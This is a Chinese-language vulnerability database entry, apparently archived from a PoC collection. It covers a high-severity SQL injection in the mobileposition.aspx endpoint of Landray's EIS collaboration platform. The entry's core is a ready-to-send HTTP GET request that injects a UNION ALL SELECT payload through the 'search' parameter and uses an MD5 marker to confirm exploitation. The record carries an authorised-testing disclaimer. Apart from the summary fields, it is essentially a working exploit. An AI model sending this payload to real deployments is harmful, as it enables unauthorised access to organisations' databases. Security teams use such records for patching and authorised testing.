---
title: 蓝凌EIS智慧协助平台 /mobileapp/address/mobileposition.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2024-04-29'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2d5c929e-2832-46dd-80be-e13c5c519a7e
biupoc_url: https://poc.biu.life/ti/bhiyt1a_zGOG8oM10E5HO95cS-_m3a2fAGjpdhAtTUEx8oK6QgVbPRmt-h6ErZ1smZxnSnplaifuqbqe0wFh1spMMaFkq7Oxl3bVXz1Y-V2XIvxuY4VHrW0dDVdfDOr2GRlTB60fXHo
references:
- https://stack.chaitin.com/vuldb/detail/2d5c929e-2832-46dd-80be-e13c5c519a7e
---

# 蓝凌EIS智慧协助平台 /mobileapp/address/mobileposition.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bhiyt1a_zGOG8oM10E5HO95cS-_m3a2fAGjpdhAtTUEx8oK6QgVbPRmt-h6ErZ1smZxnSnplaifuqbqe0wFh1spMMaFkq7Oxl3bVXz1Y-V2XIvxuY4VHrW0dDVdfDOr2GRlTB60fXHo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2024-04-29
- **PoC 状态**：Public

## 描述

蓝凌EIS智慧协助平台 /mobileapp/address/mobileposition.aspx SQL注入漏洞

## PoC

```http
GET /mobileapp/address/mobileposition.aspx?search=1')+UNION+ALL+SELECT+NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,sys.fn_sqlvarbasetostr(HashBytes('MD5','ledrnoik')),NULL,NULL,NULL--+LMRq HTTP/1.1
```

独立文件：[`pocs/2024/2024_蓝凌eis智慧协助平台-mobileapp-address-mobileposition-aspx-sql注入漏洞.http`](../../pocs/2024/2024_蓝凌eis智慧协助平台-mobileapp-address-mobileposition-aspx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/2d5c929e-2832-46dd-80be-e13c5c519a7e
